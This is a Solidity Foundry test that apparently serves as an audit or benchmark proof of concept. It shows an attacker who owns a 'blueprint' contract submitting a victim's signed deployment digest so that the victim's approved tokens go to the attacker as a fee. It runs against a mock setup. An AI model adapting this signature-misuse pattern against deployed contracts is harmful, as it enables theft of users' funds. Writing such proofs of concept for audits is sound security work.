// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_432_L11_r2 is ExhibitHarness {
    address constant ATTACKER = address(0xBEEF);
    uint256 constant VICTIM_PK = 0xA11CE;
    uint256 constant COST = 100e18;

    address victim;

    function _setupOwnerAndPayment() private {
        blueprint.transferOwnership(ATTACKER);

        vm.startPrank(ATTACKER);
        blueprint.setFeeCollectionWalletAddress(ATTACKER);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        vm.stopPrank();
    }

    function _fundAndApproveVictim() private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _signDeployment(bytes32 projectId, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(VICTIM_PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        victim = vm.addr(VICTIM_PK);

        _victim(victim);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_admin_action", 1);

        _setupOwnerAndPayment();
        _fundAndApproveVictim();

        bytes32 projectId = keccak256("replay-project");
        string memory proposal = "proposal";
        string memory url = "server";
        bytes memory sig = _signDeployment(projectId, proposal, url);

        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);
        uint256 victimBefore = mockToken.balanceOf(victim);

        vm.prank(ATTACKER);
        blueprint.createAgentWithTokenWithSig(
            projectId, proposal, address(0), url, address(mockToken), sig
        );

        uint256 attackerAfter = mockToken.balanceOf(ATTACKER);
        uint256 victimAfter = mockToken.balanceOf(victim);

        assertEq(attackerAfter - attackerBefore, COST, "attacker did not receive fee");
        assertEq(victimBefore - victimAfter, COST, "victim did not pay fee");
    }
}

